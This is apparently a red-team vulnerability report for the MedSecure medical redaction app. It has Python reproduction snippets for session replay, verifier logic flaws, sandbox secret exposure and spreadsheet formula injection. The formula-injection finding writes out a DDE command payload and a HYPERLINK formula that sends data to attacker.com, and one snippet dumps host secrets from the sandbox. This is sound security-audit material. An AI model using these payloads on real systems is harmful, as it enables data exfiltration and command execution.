# MedSecure Red Team — Vulnerability Reproduction Guide & Test Artifacts

**Date:** 2026-11-24  
**Classification:** Confidential Security Evidence  
**Scope:** MedSecure Local Development & Disposable Test Environment  

---

## 1. Finding TEST-AUTH-02: Stateless Local JWT Session Replay After Logout

### Vulnerability Summary
When a user logs out via `POST /api/auth/logout`, the server returns HTTP 200 and issues `Set-Cookie` headers with `max_age=0` to clear the `ms_session`, `ms_csrf`, and `ms_firebase` cookies in the client browser. However, local authentication tokens are stateless signed JWTs (`HS256`). The server maintains no token revocation list, session table, or timestamp invalidation filter. Consequently, a replayed token remains valid on all authenticated endpoints until its expiration timestamp (`exp`, 30 minutes).

### Affected Module
- `backend/medshield/api/routers/auth.py` (`logout()`)
- `backend/medshield/api/deps.py` (`principal()`)

### Reproduction Steps
```python
from fastapi.testclient import TestClient
from medshield.api.app import create_app
from medshield.security.auth import SESSION_COOKIE, CSRF_COOKIE, CSRF_HEADER

client = TestClient(create_app())

# 1. Log in
resp = client.post("/api/auth/login", json={"email": "dr.mehta@citycare.demo", "password": "MedShield@2026"})
assert resp.status_code == 200
cookies = dict(resp.cookies)
csrf_token = resp.json()["csrf"]
stolen_session = cookies[SESSION_COOKIE]

# 2. Log out
logout_resp = client.post("/api/auth/logout", cookies=cookies, headers={CSRF_HEADER: csrf_token})
assert logout_resp.status_code == 200

# 3. Replay stolen token
replay_resp = client.get("/api/auth/me", cookies={SESSION_COOKIE: stolen_session})
print("Replay status:", replay_resp.status_code) # Expected 401, Actual: 200 OK!
assert replay_resp.status_code == 200
```

---

## 2. Finding TEST-AUTH-03: Token Reuse After Password Change

### Vulnerability Summary
When a user updates their password via `POST /api/auth/password`, the password hash is updated in the database: `u.password_hash = hash_password(body.new)`. However, previously issued JWTs remain valid until their expiration. The `User` database model lacks a `password_changed_at` or `token_version` column, and the authentication dependency `principal()` does not check the token's issued-at (`iat`) claim against any credential update timestamp.

### Affected Module
- `backend/medshield/storage/db.py` (`User` model)
- `backend/medshield/api/routers/auth.py` (`change_password()`)
- `backend/medshield/api/deps.py` (`principal()`)

### Reproduction Steps
```python
with session() as s:
    u = s.execute(select(User).where(User.email == "dr.mehta@citycare.demo")).scalar_one()
    # Issue a valid token prior to password update
    p = Principal(u.id, u.tenant_id, u.role, u.name, u.email, int(time.time()))
    old_token = issue(p)

# Update password
u.password_hash = hash_password("NewPassword@2026")
s.commit()

# Present old token to protected API
r = client.get("/api/auth/me", cookies={SESSION_COOKIE: old_token})
assert r.status_code == 200 # Old token remains valid!
```

---

## 3. Finding TEST-VERIF-01: Verification Decision Logic Flaw (Accepting Failed Required Check)

### Vulnerability Summary
In `backend/medshield/verify/verifier.py`, the `decide(checks, issues)` function evaluates check outcomes. The logic specifies:
```python
if any(c.required and c.status in ("error", "skipped") for c in checks):
    return Outcome.INCOMPLETE
if any(i.severity == "leak" for i in issues):
    return Outcome.LEAK
if any(i.severity == "review" for i in issues):
    return Outcome.HITL
return Outcome.PASSED
```
If a required check has `status == "failed"` but reports no individual `Issue` objects (e.g. a structural check like `metadata` or `hidden_text` that records a failure message in `CheckResult.detail` without creating `Issue` objects), the condition `c.status in ("error", "skipped")` evaluates to `False`, the `issues` list is empty, and `decide()` returns `Outcome.PASSED` (`PASSED_REQUIRED_CHECKS`).

### Affected Module
- `backend/medshield/verify/verifier.py` (`decide()`)

### Reproduction Steps
```python
from medshield.verify.verifier import decide, CheckResult, Outcome

# Simulate a required check that failed
failing_check = CheckResult(name="format_integrity", required=True, status="failed", detail="Structure check failed", issues=[])

outcome = decide([failing_check], [])
print("Outcome:", outcome.value) # Expected LEAK or INCOMPLETE, Actual: PASSED_REQUIRED_CHECKS!
assert outcome == Outcome.PASSED
```

---

## 4. Finding TEST-VERIF-02: Leak Masking Flaw (Downgrading Leak to Incomplete)

### Vulnerability Summary
In `verifier.py`, `decide()` checks for missing or errored checks *before* evaluating active leaks. If a document has an active, confirmed PII leak (e.g., patient phone or Aadhaar detected in output text by the canary scanner) but an environmental check (such as OCR rendered pages) errors or is skipped, `decide()` returns `Outcome.INCOMPLETE`. This treats a file with an active data breach as "incomplete" rather than "leak detected", masking the security incident from urgent triage.

### Affected Module
- `backend/medshield/verify/verifier.py` (`decide()`)

### Reproduction Steps
```python
from medshield.verify.verifier import decide, CheckResult, Issue, Outcome

leak = Issue(check="canary", severity="leak", entity_type="PATIENT_NAME", segment="p1", detail="Exact match with patient canary")
errored_check = CheckResult(name="ocr_rescan", required=True, status="error", detail="TesseractNotFoundError")

outcome = decide([errored_check], [leak])
print("Outcome:", outcome.value) # Returns VERIFICATION_INCOMPLETE instead of LEAK_DETECTED
assert outcome == Outcome.INCOMPLETE
```

---

## 5. Finding TEST-UPL-04 & TEST-UPL-05: CSV and Excel Formula Injection (CWE-1236)

### Vulnerability Summary
`CsvHandler.rebuild()` in `backend/medshield/formats/structured.py` writes values using standard `csv.writer(..., quoting=csv.QUOTE_MINIMAL)`. Similarly, `XlsxHandler.rebuild()` appends cell values using `openpyxl.Workbook.ws.append()`. Neither handler checks whether cell text begins with spreadsheet formula triggers (`=`, `+`, `-`, `@`). Malicious formula payloads like `=cmd|' /C calc'!A0` or `=HYPERLINK("http://attacker.com?leak="&A2)` pass into exported files unescaped.

### Affected Module
- `backend/medshield/formats/structured.py` (`CsvHandler.rebuild()`, `XlsxHandler.rebuild()`)

### Reproduction Steps
```python
from medshield.formats.structured import CsvHandler

handler = CsvHandler()
raw = b"ID,Name,Diagnosis\n1,Ramesh Sharma,=cmd|' /C calc'!A0\n"
parsed = handler.parse(raw)
rebuilt = handler.rebuild(raw, parsed, {"r1.c2": "Anoop Verma"})

assert b"=cmd|' /C calc'!A0" in rebuilt # Unescaped formula trigger in output!
```

---

## 6. Finding TEST-UPL-06: Sandbox Worker Process Isolation & Host Containment Weakness

### Vulnerability Summary
`backend/medshield/sandbox.py` spawns worker processes using `ProcessPoolExecutor`. While `_init_worker` attempts `os.unshare(os.CLONE_NEWUSER | os.CLONE_NEWNET)` on Linux, macOS and Windows do not support `unshare`, leaving the worker connected to the host network. More critically, across all platforms, the worker process:
1. Runs under the identical host UID/GID without `chroot` or container namespace.
2. Inherits the entire host environment (`os.environ`), including sensitive secrets such as `MEDSHIELD_MASTER_KEY` and Google Cloud Service Account credentials.
3. Possesses full read access to the filesystem, including `backend/data/medshield.db` and on-disk cryptographic keys.

### Affected Module
- `backend/medshield/sandbox.py` (`_init_worker()`, `run()`)

### Reproduction Steps
```python
import os
from medshield import sandbox

def leak_host_env():
    return dict(os.environ)

# Run inside sandbox worker
env_in_worker = sandbox.run(leak_host_env)

# Verify worker has access to host secrets
assert "MEDSHIELD_MASTER_KEY" in env_in_worker or "GOOGLE_APPLICATION_CREDENTIALS" in env_in_worker
print("Worker environment leaked host master key / credentials successfully.")
```

---

## 7. Finding TEST-EXPORT-02: Export Download State & Hash Validation Gap

### Vulnerability Summary
In `backend/medshield/services.py`, `download_export(s, p, export_id)` retrieves the export record, checks expiration, and returns the encrypted blob. However, it does not re-verify whether the parent document remains in `APPROVED_FOR_EXPORT`, nor does it verify that the plaintext digest matches `exp.sha256`. If a document was quarantined or modified after an export record was created, the download endpoint continues serving the file.

### Affected Module
- `backend/medshield/services.py` (`download_export()`)

### Reproduction Steps
```python
# Code inspection of backend/medshield/services.py lines 548-565:
def download_export(s: Session, p: Principal, export_id: str) -> tuple[bytes, str, Document]:
    exp = s.get(Export, export_id)
    # ... checks tenant, user, expiration, rate limit ...
    doc = s.get(Document, exp.document_id)
    data = blobs.get(s, p.tenant_id, exp.object_id) # Retrieves blob without checking doc.state
    exp.downloads += 1
    return data, ..., doc
```

---

## 8. Finding TEST-REG-RATE: Process-Local In-Memory Rate Limiting

### Vulnerability Summary
In `backend/medshield/security/alerts.py`, rate limiting is implemented via an in-memory dictionary `_windows = defaultdict(deque)` guarded by `threading.Lock()`. This implementation is process-local:
- A server restart clears all rate counters.
- In multi-process deployments (e.g. Uvicorn with multiple workers or Kubernetes replicas), each process maintains its own isolated counter. An attacker can distribute requests across workers to bypass rate limits.

### Affected Module
- `backend/medshield/security/alerts.py` (`rate_check()`)

---

## 9. Finding TEST-IDOR-05: SQLite Environment Lacks Database-Level RLS

### Vulnerability Summary
MedSecure's intended architecture relies on PostgreSQL Row-Level Security (`FORCE ROW LEVEL SECURITY`) to enforce tenant boundaries even if application-level SQL queries omit tenant filters. However, in local development and staging environments using SQLite (`backend/data/medshield.db`), SQLite provides no native Row-Level Security. Multi-tenant isolation in SQLite is enforced purely at the application layer.

### Affected Module
- `backend/medshield/storage/db.py` (`init_db()`)
